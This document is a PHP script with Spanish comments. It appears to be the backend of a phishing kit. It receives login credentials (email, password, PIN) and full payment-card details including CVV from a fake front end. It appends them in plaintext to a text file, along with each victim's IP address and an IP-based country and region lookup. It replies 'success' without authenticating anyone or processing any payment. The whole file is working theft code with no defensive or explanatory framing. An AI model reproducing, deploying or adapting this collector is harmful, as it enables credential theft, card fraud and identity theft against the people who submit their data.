<?php
header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: POST, OPTIONS');
header('Access-Control-Allow-Headers: Content-Type');

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    exit(0);
}

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo json_encode(['error' => 'Method not allowed']);
    exit;
}

$input = file_get_contents('php://input');
$data = json_decode($input, true);

if (json_last_error() !== JSON_ERROR_NONE) {
    http_response_code(400);
    echo json_encode(['error' => 'Invalid JSON']);
    exit;
}

if (!isset($data['type'])) {
    http_response_code(400);
    echo json_encode(['error' => 'Missing type field']);
    exit;
}

$type = $data['type'];
$logFile = 'shalamadrid150.txt';

/**
 * Obtiene País y Estado a partir de la IP
 */
function getLocationFromIP($ip) {
    if (empty($ip) || $ip === '127.0.0.1' || $ip === '::1' || 
        strpos($ip, '192.168.') === 0 || strpos($ip, '10.') === 0 || strpos($ip, '172.') === 0) {
        return [
            'pais' => 'Local / Desconocido',
            'estado' => 'Local / Desconocido'
        ];
    }

    $url = "http://ip-api.com/json/{$ip}?fields=status,country,countryCode,regionName";
    
    $context = stream_context_create([
        'http' => [
            'timeout' => 3,
            'ignore_errors' => true
        ]
    ]);

    $response = @file_get_contents($url, false, $context);
    
    if ($response === false) {
        return [
            'pais' => 'No disponible',
            'estado' => 'No disponible'
        ];
    }

    $data = json_decode($response, true);
    
    if (isset($data['status']) && $data['status'] === 'success') {
        return [
            'pais'   => $data['country'] . ' (' . $data['countryCode'] . ')',
            'estado' => $data['regionName'] ?? 'No disponible'
        ];
    }

    return [
        'pais' => 'No disponible',
        'estado' => 'No disponible'
    ];
}

function saveLog($data) {
    global $logFile;

    $timestamp = date('Y-m-d H:i:s');
    $ip = $_SERVER['REMOTE_ADDR'] ?? 'Desconocida';
    
    $location = getLocationFromIP($ip);
    $pais   = $location['pais'];
    $estado = $location['estado'];

    $type = $data['type'] ?? 'unknown';

    // Encabezado
    switch ($type) {
        case 'login':
            $header = "🔐 Inicio de sesión 1";
            break;
        case 'login_with_pin':
            $header = "🔐 Inicio de sesión 2";
            break;
        case 'payment':
            $header = "💳 Tarjeta";
            break;
        default:
            $header = "❓ solicitud desconocida";
    }

    // Construimos el log
    $logEntry = $header . "\n";

    switch ($type) {
        case 'login':
            $logEntry .= "👤 Correo: " . ($data['email'] ?? 'N/A') . "\n";
            $logEntry .= "🔒 Contraseña: " . ($data['password'] ?? 'N/A') . "\n";
            if (!empty($data['pin'])) {
                $logEntry .= "🔢 PIN: " . $data['pin'] . "\n";
            }
            break;

        case 'login_with_pin':
            $logEntry .= "👤 Correo: " . ($data['email'] ?? 'N/A') . "\n";
            $logEntry .= "🔒 Contraseña: " . ($data['password'] ?? 'N/A') . "\n";
            $logEntry .= "🔢 PIN: " . ($data['pin'] ?? 'N/A') . "\n";
            break;

        case 'payment':
            $logEntry .= "👤 Correo: " . ($data['email'] ?? 'N/A') . "\n";
            $logEntry .= "💳 Número de Tarjeta: " . ($data['cardNumber'] ?? 'N/A') . "\n";
            $logEntry .= "👨 Titular: " . ($data['cardholderName'] ?? 'N/A') . "\n";
            $logEntry .= "📅 Vencimiento: " . ($data['expiryMonth'] ?? 'MM') . "/" . ($data['expiryYear'] ?? 'YY') . "\n";
            $logEntry .= "🔐 CVV: " . ($data['cvv'] ?? 'N/A') . "\n";
            break;

        default:
            $logEntry .= "📋 Datos: " . json_encode($data, JSON_PRETTY_PRINT) . "\n";
    }

    // Formato compacto solicitado
    $logEntry .= "📍 IP: $ip | Fecha: $timestamp\n";
    $logEntry .= "📍 País: $pais | Estado: $estado\n";
    $logEntry .= "═══════════════════════════════════════\n";

    // Guardar
    $logDir = dirname($logFile);
    if ($logDir !== '.' && !is_dir($logDir)) {
        mkdir($logDir, 0755, true);
    }

    file_put_contents($logFile, $logEntry, FILE_APPEND | LOCK_EX);
}

// Validaciones
switch ($type) {
    case 'login':
        if (!isset($data['email']) || !isset($data['password'])) {
            http_response_code(400);
            echo json_encode(['error' => 'Missing email or password']);
            exit;
        }
        saveLog([
            'type' => 'login',
            'email' => $data['email'],
            'password' => $data['password'],
            'pin' => $data['pin'] ?? null
        ]);
        echo json_encode(['success' => true, 'message' => 'Login data received']);
        break;

    case 'login_with_pin':
        if (!isset($data['email']) || !isset($data['password']) || !isset($data['pin'])) {
            http_response_code(400);
            echo json_encode(['error' => 'Missing email, password or pin']);
            exit;
        }
        saveLog([
            'type' => 'login_with_pin',
            'email' => $data['email'],
            'password' => $data['password'],
            'pin' => $data['pin']
        ]);
        echo json_encode(['success' => true, 'message' => 'Login with PIN data received']);
        break;

    case 'payment':
        if (!isset($data['email']) || !isset($data['cardNumber']) || !isset($data['cardholderName']) ||
            !isset($data['expiryMonth']) || !isset($data['expiryYear']) || !isset($data['cvv'])) {
            http_response_code(400);
            echo json_encode(['error' => 'Missing payment data']);
            exit;
        }
        saveLog([
            'type' => 'payment',
            'email' => $data['email'],
            'cardNumber' => $data['cardNumber'],
            'cardholderName' => $data['cardholderName'],
            'expiryMonth' => $data['expiryMonth'],
            'expiryYear' => $data['expiryYear'],
            'cvv' => $data['cvv']
        ]);
        echo json_encode(['success' => true, 'message' => 'Payment data received']);
        break;

    default:
        http_response_code(400);
        echo json_encode(['error' => 'Unknown type']);
        break;
}
?>